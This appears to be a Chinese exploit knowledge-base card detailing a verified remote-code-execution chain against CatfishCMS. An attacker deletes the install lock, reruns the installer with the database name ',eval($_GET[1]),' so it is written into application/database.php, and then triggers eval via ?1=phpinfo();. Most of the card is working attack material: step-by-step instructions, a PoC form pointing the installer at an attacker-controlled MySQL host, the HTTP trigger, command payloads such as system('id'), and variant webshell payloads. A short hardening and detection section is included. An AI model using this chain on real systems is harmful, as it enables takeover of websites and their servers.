---
id: web-php-catfishcms-reinstall-database-name-eval-database-php-injection
title: CatfishCMS 删 application/install.lock 与 .htaccess 后重装：安装向导数据库名 `',eval($_GET[1]),'` 闭引号写入 application/database.php，访问 ?1=phpinfo(); 触发 RCE
type: scenario
domain: web
path: web/php/rce
technique: catfishcms-reinstall-database-name-database-php-code-injection
tags:
- php
- catfish
- cms
- rce
- config-injection
- installer
- reinstall
- database-name-injection
- post-auth
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T14:36:52+08:00'
  notes: 已对照原文核对：图02 removeSlide 源码、图03 slideshow 未过滤入库、图06/07 domain 改为 /data/b/111.jpg、图08/09 slide_pic 落库、图10 删除响应 true、图11 application 目录残留文件、图12 数据库名 ',eval($_GET[1]),'、图13 安装完成、图14 database.php 写出 '',eval($_GET[1]),'',、图15 /application/database.php?1=phpinfo(); 回显 PHP Version 7.0.32，全链成立；4.8.75 为靶机环境版本非受影响区间，未写 affected_versions 正确；与 install-config-unescaped-dbname/hsycms/discuz/douphp 等卡为不同 CMS 与入口，非重复。
url: /docs/web/php/rce/web-php-catfishcms-reinstall-database-name-eval-database-php-injection/
draft: false
kb_aliases:
- CatfishCMS 重装 getshell
- 删 install.lock 重装
- 数据库名注入 database.php
- 安装向导配置写入注入
- eval($_GET[1]) 注入
---

## 一句话结论

CatfishCMS 的安装锁与 application 目录访问限制被移除后（先借后台任意文件删除删掉 `application/install.lock` 与 `application/.htaccess`），即可重新走安装向导：数据库配置步骤把「数据库名」填 `',eval($_GET[1]),'`（「数据库服务器」填攻击者自己的 MySQL/VPS 让安装连接建表成功），安装程序把该值不经转义拼进 `'database' => '<值>',` 模板，写出的 `application/database.php` 变成 `'database' => '',eval($_GET[1]),'',`；直接访问 `/application/database.php?1=phpinfo();` 即执行 eval，获得代码执行。

## 原理

- **安装锁**：CMS 已安装后用 `application/install.lock` 阻止重装。删掉锁文件后安装向导可重入（本链用后台 removeSlide 的任意文件删除删锁；若安装目录残留未删也可直接进入）。
- **配置写入不转义**：安装向导把用户提交的数据库配置拼进 `application/database.php`（ThinkPHP 风格数组，形如 `'database' => '<输入>',`），只做模板替换/字符串拼接，无 `addslashes`/`var_export`/白名单。
- **闭合引号注入**：数据库名填 `',eval($_GET[1]),'`，写入行为：
  ```php
  'database'  => '',eval($_GET[1]),'',
  ```
  第一个单引号闭合原字符串（成为空串），逗号结束这个数组元素后 `eval($_GET[1])` 作为数组值表达式在 include 时执行，随后 `''` 是下一个空数组元素，整行语法合法。
- **触发**：PHP 7.0.32 环境下直接请求 `/application/database.php?1=phpinfo();` 回显 phpinfo。查询串键名 `1` 在 `$_GET` 中以整数键 `1` 可读，值为 `phpinfo();`。
- **删 .htaccess 的原因**：ThinkPHP 等框架的 `application` 目录通常放 `.htaccess` 限制从 Web 直接访问（如 Deny from all），不删就无法直接请求 `database.php`，eval 不会触发。
- **安装连接校验的绕过**：安装向导会先连接数据库并建表/导入数据，攻击者不知道目标 MySQL 口令时，把「数据库服务器」改成攻击者自己控制的公网 MySQL（VPS，示例 `199.115.229.18`），用自己知道的口令让安装跑到「安装完成」，同时把注入的 database.php 写进目标。
- 为什么不是任意写入：database.php 内容只能经安装向导写，删锁重装是让其重新生成并带入未转义库名的入口；这属于“把可控字符串当代码写进可执行 PHP 文件”的配置注入类 RCE。

## 触发条件

- 有 CatfishCMS 后台管理员会话（本链先用 removeSlide 参数不一致任意文件删除删锁），或 `application/install.lock` 不存在/安装目录残留。
- 能删除 `application/install.lock` 与 `application/.htaccess`（或 application 目录本来就可被 Web 直接访问）。
- 安装向导可访问，接受数据库主机、端口、用户名、口令、数据库名并写入 `application/database.php`。
- 攻击者有一个可连接的 MySQL（自建 VPS）充当「数据库服务器」，让安装连接/建表步骤走完（不知道目标库口令时的实战做法）。
- `application/database.php` 可从 Web 直接访问或能被文件包含。

## 利用步骤

1. 用任意文件删除删掉 `application/install.lock` 与 `application/.htaccess`（见关联卡；删 .htaccess 后 application 目录 PHP 可直接请求）。
2. 访问重新安装向导，进入数据库配置步骤（图 12 界面）。
3. 「数据库服务器」填攻击者 VPS 地址（如 `199.115.229.18`）、端口 `3306`、用户名 `root`、密码填自己设的口令、「数据库名」填 `',eval($_GET[1]),'`，下一步。
4. 等待安装完成（页面提示“安装马上完成，休息一会儿吧!”）。
5. 检查/请求 `/application/database.php`，可见 `'hostname' => '199.115.229.18'` 与 `'database' => '',eval($_GET[1]),'',`（图 14）。
6. 请求 `/CatfishCMS-4.8.75/application/database.php?1=phpinfo();` 返回 phpinfo（PHP Version 7.0.32，图 15），证明 eval 执行；随后可用 `?1=system('id');` 等命令载荷。

## PoC

```text
# 安装向导数据库配置步骤表单
数据库服务器: 199.115.229.18     # 攻击者自建 MySQL/VPS，绕过未知目标库口令
数据库端口:   3306
数据库用户名: root
数据库密码:   <自定口令>
数据库名:     ',eval($_GET[1]),'
```

写出的 `application/database.php`：

```php
return [
    // 数据库类型
    'type'      => 'mysql',
    // 服务器地址
    'hostname'  => '199.115.229.18',
    // 数据库名
    'database'  => '',eval($_GET[1]),'',
    // 用户名
    ...
];
```

触发：

```http
GET /CatfishCMS-4.8.75/application/database.php?1=phpinfo(); HTTP/1.1
Host: target
```

```text
响应为 phpinfo() 页面（PHP Version 7.0.32）
```

## 变体与关联

- 变体：payload 随模板引号风格调整——单引号模板用 `',eval($_GET[1]),'`；双引号模板需 `",eval($_GET[1]),"`；需要注释掉模板尾部残留时用 `#` 或 `//`（如 `x',@eval($_POST[p]),#`）。
- 变体：不能删 `.htaccess` 时，改用 LFI 包含 `application/database.php` 触发 eval；或删锁后走安装向导其它字段（站点 URL、表前缀）写配置。
- 关联：[[web-php-rce-install-config-unescaped-dbname]]（安装向导未转义库名写 config 同类）、[[web-php-rce-hsycms-install-write-config-dbname-prefix-injection]]、[[web-php-rce-douphp-config-reinstall-file-put-contents]]、[[web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection]]、[[web-generic-auth-cms-reinstall-install-lock-check-patterns]]、[[web-php-catfishcms-removeslide-slide-domain-unlink-file-delete]]（前置任意文件删除）。
- 边界：安装锁删不掉且安装入口强制校验锁时重装不可达；`database.php` 被 open_basedir/.htaccess 挡住且不能包含时 eval 不触发；若安装向导在写配置前还会用带引号的库名执行建库 SQL 报错，需按报错调整 payload（本例安装完成写出配置，未受阻）。

## 检测与防御

- 修复：安装完成后删除 install 目录或保护 `install.lock`（安装入口强制检查锁），`application` 目录禁止 Web 直接访问；写配置用 `var_export` 或模板变量白名单，禁止字符串拼接。
- 加固：`install.lock`、`.htaccess` 设为 Web 进程不可删除（属主 root/只读）；`database.php` 放 Web 根外或由服务器规则拒绝直接访问；后台最小权限。
- 检测：`application/install.lock` 或 `application/.htaccess` 消失；`/install` 被访问；安装完成后 `application/database.php` 被修改；请求 `/application/database.php` 且带查询参数（`?1=`、`phpinfo(`、`system(`、`eval`）或大量异常访问；后台站点域名/幻灯片被改成含路径形态（配合删锁的任意文件删除行为）。
